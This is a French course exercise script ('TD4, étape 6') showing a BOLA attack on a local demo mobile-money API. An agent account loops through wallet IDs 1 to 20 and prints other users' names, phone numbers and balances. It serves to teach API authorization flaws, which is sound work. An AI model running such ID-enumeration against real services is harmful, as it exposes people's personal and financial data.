"""TD4, étape 6 : Awa, agente honnête en apparence, parcourt les wallets des autres agents.

Lancer l'API avec les comptes de démonstration, puis : uv run --env-file .env python attaque_bola.py
(GOPAY_API permet de viser un autre port, par exemple GOPAY_API=http://127.0.0.1:8010.)
"""

import os

import httpx

API = os.environ.get("GOPAY_API", "http://127.0.0.1:8000")
MDP = os.environ["GOPAY_MDP_DEMO"]


def jeton(client: httpx.Client, login: str) -> dict[str, str]:
    """Se connecte et renvoie l'en-tête Authorization à joindre aux requêtes."""
    r = client.post("/auth/token", data={"username": login, "password": MDP})
    r.raise_for_status()
    return {"Authorization": f"Bearer {r.json()['access_token']}"}


with httpx.Client(base_url=API) as client:
    # Préparation : Moussa ouvre trois wallets pour ses clients.
    moussa = jeton(client, "moussa")
    for i in range(3):
        corps = {"nom": f"Client de Moussa {i}", "telephone": f"+22177100000{i}"}
        client.post("/v1/wallets", json=corps, headers=moussa)

    # L'attaque : Awa essaie simplement les identifiants les uns après les autres.
    awa = jeton(client, "awa")
    voles = []
    for wallet_id in range(1, 21):
        r = client.get(f"/v1/wallets/{wallet_id}", headers=awa)
        if r.status_code == 200:
            w = r.json()
            voles.append(w)
            print(f"wallet {w['id']:>3} : {w['nom']:<20} {w['telephone']}  solde {w['solde']} FCFA")
    print(f"\n{len(voles)} wallet(s) lu(s) par Awa, alors qu'elle n'en a ouvert aucun.")
